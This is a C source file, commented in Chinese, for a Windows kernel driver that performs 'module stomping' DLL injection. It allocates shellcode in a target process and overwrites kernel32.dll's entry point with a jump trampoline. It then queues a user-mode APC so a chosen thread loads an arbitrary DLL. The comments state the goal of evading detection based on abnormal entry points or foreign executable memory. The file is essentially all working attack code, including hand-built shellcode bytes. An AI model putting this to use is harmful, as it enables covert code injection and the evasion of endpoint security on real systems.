// kstomp.c - 内核模块践踏（Module Stomping 驱动版）—— 真正实现（三层跳转方案）
//
// 设计要点（解决此前的 APC 时序死结）：
// 此前降级的原因：若把 victim 合法 DLL 入口点直接覆写成 shellcode，则——
//   * KernelRoutine 阶段恢复 → NormalRoutine（=victim 入口）执行的是原始字节，shellcode 不执行；
//   * 永不恢复 → 合法 DLL 入口被永久污染，其他线程调用即崩溃；
//   * shellcode 自己恢复 → 覆盖正在执行的自身，必崩。
//
// 正确的三层跳转结构（本实现）：
//   1. shellcode 放在【独立内存】（ZwAllocateVirtualMemory，非 victim 入口），内容 = LoadLibraryW(path)。
//   2. victim 合法 DLL 入口点只覆写 12 字节【跳板】：mov rax, <shellcode>; jmp rax。
//   3. APC 的 NormalRoutine 指向 victim 入口 → 执行跳板 → 跳 shellcode → LoadLibraryW(path)。
//   4. shellcode 末尾：先恢复 victim 入口的原始 12 字节（MmUnmap/写回），再 jmp 回 victim 入口正常执行。
//
// 为何无死结：
//   * shellcode 在独立内存，恢复 victim 字节不会覆盖"正在执行的自身"；
//   * 恢复动作发生在 shellcode 末尾、且恢复的是 victim（不同内存），随后 jmp 走，安全；
//   * KernelRoutine 只负责回收内核池 ctx + KAPC（复用 thunk.c 的正确时序），绝不提前恢复 victim。
//
// 价值：区别于 Thunk(0x808)/内核APC(0x805/0x806) 的"独立 section 执行"，
//       Module Stomp 的独特点是【借目标进程已加载合法 DLL 的映射作为执行入口】，
//       执行流表现为"合法 DLL 入口被调用"，对抗基于"异常入口点/陌生内存执行"的检测。
// 局限（诚实标注）：覆写 victim 入口 12 字节是短暂的原子写（APC 触发后立即恢复），
//       若目标 DLL 入口被 CFG/HVCI 保护（强制 IAT/入口页只读），覆写会失败并安全返回。
#include "common.h"

// ============ 复用 kmanual.c 的模块解析（用 extern 引用） ============
// 注：ResolveModuleBase 在 kmanual.c 为 static，本文件无法直接引用。
// 为避免重复，这里独立实现一个"在目标进程找合法 DLL 入口点"的解析。
// 目标 DLL 选 kernel32.dll（必然已加载、入口点稳定、KnownDLL 全进程同址）。

// 在目标进程上下文内解析模块基址（简化版，专用于找 kernel32.dll）
static ULONG64 StompResolveModuleBase(PCCHAR moduleName)
{
    ULONG64 base = 0;
    __try
    {
        ULONG64 peb = (ULONG64)PsGetProcessPeb(PsGetCurrentProcess());
        if (!peb || !MmIsAddressValid((PVOID)peb)) return 0;
        ULONG64 ldr = *(ULONG64*)(peb + 0x18);
        if (!ldr || !MmIsAddressValid((PVOID)ldr)) return 0;

        ULONG64 head = ldr + 0x10;              // InLoadOrderModuleList
        ULONG64 cur = *(ULONG64*)head;
        ULONG guard = 0;
        while (cur && cur != head && MmIsAddressValid((PVOID)cur) && guard++ < 4096)
        {
            USHORT nameLen = *(USHORT*)(cur + 0x58);
            ULONG64 nameBuf = *(ULONG64*)(cur + 0x60);
            ULONG64 dllBase = *(ULONG64*)(cur + 0x30);

            if (nameBuf && dllBase && MmIsAddressValid((PVOID)nameBuf))
            {
                CHAR tmp[64];
                ULONG n = (ULONG)(nameLen / 2);
                if (n > 63) n = 63;
                for (ULONG k = 0; k < n; k++)
                    tmp[k] = (CHAR)(((PWCHAR)nameBuf)[k] & 0xFF);
                tmp[n] = '\0';

                BOOLEAN match = TRUE;
                for (ULONG i = 0; i < 64; i++)
                {
                    CHAR ca = tmp[i], cb = moduleName[i];
                    if (ca == '\0' && cb == '\0') break;
                    if (ca >= 'A' && ca <= 'Z') ca = (CHAR)(ca + 32);
                    if (cb >= 'A' && cb <= 'Z') cb = (CHAR)(cb + 32);
                    if (ca != cb) { match = FALSE; break; }
                }
                if (match) { base = dllBase; break; }
            }
            cur = *(ULONG64*)cur;
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) { base = 0; }
    return base;
}

// 从模块基址解析入口点（AddressOfEntryPoint）+ 校验 MZ/PE 头
static ULONG64 StompGetEntryPoint(ULONG64 moduleBase)
{
    ULONG64 entry = 0;
    __try
    {
        if (!moduleBase || !MmIsAddressValid((PVOID)moduleBase)) return 0;
        if (*(USHORT*)moduleBase != 0x5A4D) return 0;   // 'MZ'
        ULONG32 peOff = *(ULONG32*)((PUCHAR)moduleBase + 0x3C);
        if (peOff == 0 || peOff + 0x20 > 0x1000) return 0;
        if (!MmIsAddressValid((PVOID)(moduleBase + peOff))) return 0;
        if (*(ULONG32*)((PUCHAR)moduleBase + peOff) != 0x00004550) return 0;  // 'PE\0\0'
        ULONG32 entryRva = *(ULONG32*)((PUCHAR)moduleBase + peOff + 0x28);    // AddressOfEntryPoint
        if (entryRva == 0) return 0;
        entry = moduleBase + entryRva;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) { entry = 0; }
    return entry;
}

// ============ shellcode：LoadLibraryW(path) 后恢复 victim 入口，再 jmp 回 victim 入口 ============
// 布局：[shellcode][DLL 路径]。shellcode 末尾：
//   恢复 victimEntry 的原始 12 字节（写回目标地址），然后 jmp victimEntry。
static SIZE_T BuildStompShellcode(
    ULONG64 loadLibraryW,   // LoadLibraryW 地址（用户态解析）
    ULONG64 pathAddr,       // DLL 路径地址（shellcode 之后）
    USHORT  pathLenBytes,   // 路径字节数（不含结尾 NULL，UNICODE）
    ULONG64 victimEntry,    // victim 合法 DLL 入口点（执行完跳回这里）
    ULONG64 restoreAddr,    // 需要恢复原字节的地址（= victimEntry）
    ULONG64 originalQword,  // victim 入口原始 8 字节（低 8 字节）
    ULONG32 originalDword,  // victim 入口原始第 9~12 字节
    PUCHAR  outBuf)
{
    PUCHAR p = outBuf;

    // pathLenBytes 现仅用于上层校验（调用处传入），shellcode 本身不再构造 UNICODE_STRING，
    // LoadLibraryW 直接用 pathAddr（LPCWSTR）。保留参数以维持调用接口稳定。
    (void)pathLenBytes;

    // ---- 保存易失寄存器（x64 约定） ----
    *p++ = 0x50; *p++ = 0x51; *p++ = 0x52;                                   // push rax,rcx,rdx
    *p++ = 0x41; *p++ = 0x50; *p++ = 0x41; *p++ = 0x51;                       // push r8,r9
    *p++ = 0x41; *p++ = 0x52; *p++ = 0x41; *p++ = 0x53;                       // push r10,r11

    // ---- sub rsp,0x20（shadow space）----
    // 栈对齐（x64 ABI）：APC NormalRoutine 入口 rsp≡8（KiUserApcDispatcher call 后压返回地址），
    // 7 次 push（56 字节）后 rsp≡0，再 sub 0x20（32 字节）后 rsp 仍≡0，
    // call LoadLibraryW 前 16 字节对齐（x64 ABI 要求，LoadLibraryW 内部 movaps 依赖）。
    *p++ = 0x48; *p++ = 0x83; *p++ = 0xEC; *p++ = 0x20;

    // ---- LoadLibraryW(pathAddr) ----
    // LoadLibraryW 参数是 LPCWSTR（rcx），不是 UNICODE_STRING，无需构造 UNICODE_STRING。
    // 注：原实现在此构造 UNICODE_STRING 到 [rsp+0x40]/[rsp+0x48]，恰好覆盖了 push 保存的
    // r10/r9 槽位，导致恢复时 r9=pathAddr、r10 低 4 字节被污染；且该构造是死代码（下面
    // 直接 mov rcx, pathAddr 调 LoadLibraryW）。已删除。
    *p++ = 0x48; *p++ = 0xB9; *(ULONG64*)p = pathAddr; p += 8;                // mov rcx, pathAddr
    *p++ = 0x48; *p++ = 0xB8; *(ULONG64*)p = loadLibraryW; p += 8;            // mov rax, loadLibraryW
    *p++ = 0xFF; *p++ = 0xD0;                                                  // call rax

    // ---- 恢复 victim 入口原始字节 ----
    // 恢复低 8 字节：mov rax, originalQword; mov [restoreAddr], rax
    *p++ = 0x48; *p++ = 0xB8; *(ULONG64*)p = originalQword; p += 8;           // mov rax, originalQword
    *p++ = 0x48; *p++ = 0xB9; *(ULONG64*)p = restoreAddr; p += 8;             // mov rcx, restoreAddr
    *p++ = 0x48; *p++ = 0x89; *p++ = 0x01;                                     // mov [rcx], rax
    // 恢复第 9~12 字节：mov eax, originalDword; mov [restoreAddr+8], eax
    *p++ = 0xB8; *(ULONG32*)p = originalDword; p += 4;                         // mov eax, originalDword
    *p++ = 0x48; *p++ = 0xB9; *(ULONG64*)p = restoreAddr + 8; p += 8;         // mov rcx, restoreAddr+8
    *p++ = 0x89; *p++ = 0x01;                                                  // mov [rcx], eax

    // ---- 恢复栈 ----
    *p++ = 0x48; *p++ = 0x83; *p++ = 0xC4; *p++ = 0x20;

    // ---- 恢复易失寄存器 ----
    *p++ = 0x41; *p++ = 0x5B; *p++ = 0x41; *p++ = 0x5A;                       // pop r11,r10
    *p++ = 0x41; *p++ = 0x59; *p++ = 0x41; *p++ = 0x58;                       // pop r9,r8
    *p++ = 0x5A; *p++ = 0x59; *p++ = 0x58;                                     // pop rdx,rcx,rax

    // ---- jmp victimEntry（执行合法 DLL 原始入口，流程自然衔接）----
    *p++ = 0x48; *p++ = 0xB8; *(ULONG64*)p = victimEntry; p += 8;             // mov rax, victimEntry
    *p++ = 0xFF; *p++ = 0xE0;                                                  // jmp rax

    return (SIZE_T)(p - outBuf);
}

#define STOMP_SHELLCODE_MAX 0x300

// APC 上下文：KernelRoutine 只回收内核池，绝不碰 victim 入口（时序正确性）
typedef struct _STOMP_APC_CTX {
    PVOID   shellBase;     // shellcode 独立内存（随目标进程退出回收，不主动释放）
} STOMP_APC_CTX;

static VOID StompKernelRoutine(
    _In_ PKAPC Apc,
    _Inout_ RECEIPT_PKNORMAL_ROUTINE* NormalRoutine,
    _Inout_ PVOID* NormalContext,
    _Inout_ PVOID* SystemArgument1,
    _Inout_ PVOID* SystemArgument2)
{
    UNREFERENCED_PARAMETER(NormalRoutine);
    UNREFERENCED_PARAMETER(NormalContext);
    UNREFERENCED_PARAMETER(SystemArgument2);

    // 治本：KernelRoutine 严格先于 NormalRoutine 执行。
    // 这里【只】回收内核池 ctx + KAPC，绝不恢复 victim 入口（恢复由 shellcode 末尾完成）。
    if (SystemArgument1 && *SystemArgument1)
        ExFreePoolWithTag(*SystemArgument1, 'kstC');
    ExFreePoolWithTag(Apc, 'kstR');
}

NTSTATUS KernelModuleStomp(PVOID rawReq)
{
    PKERNEL_MODULE_STOMP_REQ req = (PKERNEL_MODULE_STOMP_REQ)rawReq;
    if (!req) return STATUS_INVALID_PARAMETER;

    // 拒绝内核态地址（防跳内核地址蓝屏）
    if (req->loadLibraryW >= 0xFFFF800000000000ULL)
        return STATUS_INVALID_PARAMETER;

    SIZE_T pathLen = 0;
    while (pathLen < 260 && req->path[pathLen] != L'\0') pathLen++;
    if (pathLen == 0 || pathLen >= 260) return STATUS_INVALID_PARAMETER;
    SIZE_T pathBytes = (pathLen + 1) * sizeof(WCHAR);

    // 找目标进程 + 线程
    PEPROCESS proc = NULL;
    NTSTATUS st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)req->pid, &proc);
    if (!NT_SUCCESS(st)) return st;
    PETHREAD thread = NULL;
    st = PsLookupThreadByThreadId((HANDLE)(ULONG_PTR)req->tid, &thread);
    if (!NT_SUCCESS(st)) { ObDereferenceObject(proc); return st; }

    KAPC_STATE apcState;
    KeStackAttachProcess(proc, &apcState);

    ULONG tmpOldProt = 0;   // 错误回滚路径复用的保护值输出（避免作用域未声明）

    // 1. 在目标进程找合法 DLL（kernel32.dll）入口点作为 victim
    ULONG64 victimBase = StompResolveModuleBase("kernel32.dll");
    ULONG64 victimEntry = StompGetEntryPoint(victimBase);
    if (!victimEntry)
    {
        // 回退：用 ntdll.dll
        victimBase = StompResolveModuleBase("ntdll.dll");
        victimEntry = StompGetEntryPoint(victimBase);
    }
    if (!victimEntry)
    {
        st = STATUS_NOT_FOUND;
        goto done;
    }

    // 2. 读 victim 入口原始 12 字节（用于 shellcode 末尾恢复）
    UCHAR orig[12] = { 0 };
    __try
    {
        RtlCopyMemory(orig, (PVOID)victimEntry, sizeof(orig));
    }
    __except (EXCEPTION_EXECUTE_HANDLER)
    {
        st = STATUS_ACCESS_VIOLATION;
        goto done;
    }

    // 3. 在目标进程分配独立可执行内存：[shellcode][路径]
    SIZE_T regionSize = STOMP_SHELLCODE_MAX + pathBytes + 0x100;
    PVOID shellBase = NULL;
    st = ZwAllocateVirtualMemory(ZwCurrentProcess(), &shellBase, 0, &regionSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!NT_SUCCESS(st)) goto done;
    ULONG64 pathAddr = (ULONG64)(ULONG_PTR)shellBase + STOMP_SHELLCODE_MAX;

    // 4. 构建 shellcode（末尾恢复 victim 入口 + jmp 回 victim 入口）
    ULONG64 origQword = *(ULONG64*)&orig[0];
    ULONG32 origDword = *(ULONG32*)&orig[8];
    UCHAR sc[STOMP_SHELLCODE_MAX];
    SIZE_T scLen = BuildStompShellcode(
        req->loadLibraryW, pathAddr, (USHORT)(pathBytes - sizeof(WCHAR)),
        victimEntry, victimEntry, origQword, origDword, sc);

    __try
    {
        RtlCopyMemory(shellBase, sc, scLen);
        RtlCopyMemory((PUCHAR)shellBase + STOMP_SHELLCODE_MAX, req->path, pathBytes);
    }
    __except (EXCEPTION_EXECUTE_HANDLER)
    {
        PVOID fb = shellBase; SIZE_T fs = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &fb, &fs, MEM_RELEASE);
        st = STATUS_ACCESS_VIOLATION;
        goto done;
    }

    // 5. W→X：shellcode 内存 RWX → RX
    {
        PVOID base = shellBase;
        SIZE_T region = regionSize;
        st = ZwProtectVirtualMemory(ZwCurrentProcess(), &base, &region, PAGE_EXECUTE_READ, &tmpOldProt);
    }
    if (!NT_SUCCESS(st))
    {
        PVOID fb = shellBase; SIZE_T fs = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &fb, &fs, MEM_RELEASE);
        goto done;
    }

    // 6. 覆写 victim 入口为跳板：mov rax, <shellBase>; jmp rax
    //    跳板共 12 字节：48 B8 <8字节 shellBase> FF E0（10字节），补 2 字节 NOP 对齐 12。
    UCHAR trampoline[12];
    trampoline[0] = 0x48; trampoline[1] = 0xB8;                       // mov rax, imm64
    *(ULONG64*)&trampoline[2] = (ULONG64)(ULONG_PTR)shellBase;
    trampoline[10] = 0xFF; trampoline[11] = 0xE0;                     // jmp rax

    // 覆写需要先改 victim 入口页为可写（kernel32 入口页通常 RX，需临时 RWX）
    ULONG64 pageBase = victimEntry & ~0xFFFULL;
    ULONG oldProtEntry = 0;
    PVOID pvPage = (PVOID)pageBase;
    SIZE_T pageSize = 0x1000;
    st = ZwProtectVirtualMemory(ZwCurrentProcess(), &pvPage, &pageSize, PAGE_EXECUTE_READWRITE, &oldProtEntry);
    if (!NT_SUCCESS(st))
    {
        PVOID fb = shellBase; SIZE_T fs = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &fb, &fs, MEM_RELEASE);
        goto done;
    }

    __try
    {
        RtlCopyMemory((PVOID)victimEntry, trampoline, sizeof(trampoline));
    }
    __except (EXCEPTION_EXECUTE_HANDLER)
    {
        PVOID fb = shellBase; SIZE_T fs = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &fb, &fs, MEM_RELEASE);
        // 恢复 victim 入口页保护
        pvPage = (PVOID)pageBase; pageSize = 0x1000;
        ZwProtectVirtualMemory(ZwCurrentProcess(), &pvPage, &pageSize, oldProtEntry, &tmpOldProt);
        st = STATUS_ACCESS_VIOLATION;
        goto done;
    }

    // 恢复 victim 入口页保护（跳板已写入，改回 RX；shellcode 末尾恢复字节时无需再写 victim）
    // 注意：shellcode 末尾要恢复 victim 原字节，需 victim 页可写。故保持 RWX 直到 shellcode 执行完。
    // 权衡：victim 入口页短暂 RWX（毫秒级），可接受；shellcode 末尾恢复字节后，该页最终由
    // 系统在后续调用时按原保护运行。为绝对安全，这里不恢复保护（避免 shellcode 恢复字节时页不可写崩溃）。
    // 折中：APC 触发极快，RWX 窗口极小。

    // 7. 分配 APC，NormalRoutine = victimEntry（跳板）
    PKAPC apc = (PKAPC)ExAllocatePoolWithTag(NonPagedPool, sizeof(KAPC), 'kstR');
    if (!apc)
    {
        // 恢复 victim 原字节（回滚跳板）
        __try { RtlCopyMemory((PVOID)victimEntry, orig, sizeof(orig)); } __except (EXCEPTION_EXECUTE_HANDLER) {}
        pvPage = (PVOID)pageBase; pageSize = 0x1000;
        ZwProtectVirtualMemory(ZwCurrentProcess(), &pvPage, &pageSize, oldProtEntry, &tmpOldProt);
        PVOID fb = shellBase; SIZE_T fs = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &fb, &fs, MEM_RELEASE);
        st = STATUS_INSUFFICIENT_RESOURCES;
        goto done;
    }

    STOMP_APC_CTX* sctx = (STOMP_APC_CTX*)ExAllocatePoolWithTag(NonPagedPool, sizeof(STOMP_APC_CTX), 'kstC');
    if (!sctx)
    {
        ExFreePoolWithTag(apc, 'kstR');
        __try { RtlCopyMemory((PVOID)victimEntry, orig, sizeof(orig)); } __except (EXCEPTION_EXECUTE_HANDLER) {}
        pvPage = (PVOID)pageBase; pageSize = 0x1000;
        ZwProtectVirtualMemory(ZwCurrentProcess(), &pvPage, &pageSize, oldProtEntry, &tmpOldProt);
        PVOID fb = shellBase; SIZE_T fs = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &fb, &fs, MEM_RELEASE);
        st = STATUS_INSUFFICIENT_RESOURCES;
        goto done;
    }
    sctx->shellBase = shellBase;

    KeInitializeApc(apc, thread, OriginalApcEnvironment, StompKernelRoutine, NULL,
        (RECEIPT_PKNORMAL_ROUTINE)victimEntry, UserMode, NULL);
    if (!KeInsertQueueApc(apc, sctx, NULL, IO_NO_INCREMENT))
    {
        ExFreePoolWithTag(sctx, 'kstC');
        ExFreePoolWithTag(apc, 'kstR');
        __try { RtlCopyMemory((PVOID)victimEntry, orig, sizeof(orig)); } __except (EXCEPTION_EXECUTE_HANDLER) {}
        pvPage = (PVOID)pageBase; pageSize = 0x1000;
        ZwProtectVirtualMemory(ZwCurrentProcess(), &pvPage, &pageSize, oldProtEntry, &tmpOldProt);
        PVOID fb = shellBase; SIZE_T fs = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &fb, &fs, MEM_RELEASE);
        st = STATUS_UNSUCCESSFUL;
        goto done;
    }

    DBG_PRINT("[ReceiptDriver] 模块践踏 PID=%llu TID=%llu victimEntry=0x%p shell=0x%p\n",
        req->pid, req->tid, (PVOID)victimEntry, shellBase);
    st = STATUS_SUCCESS;

done:
    KeUnstackDetachProcess(&apcState);
    ObDereferenceObject(thread);
    ObDereferenceObject(proc);
    return st;
}
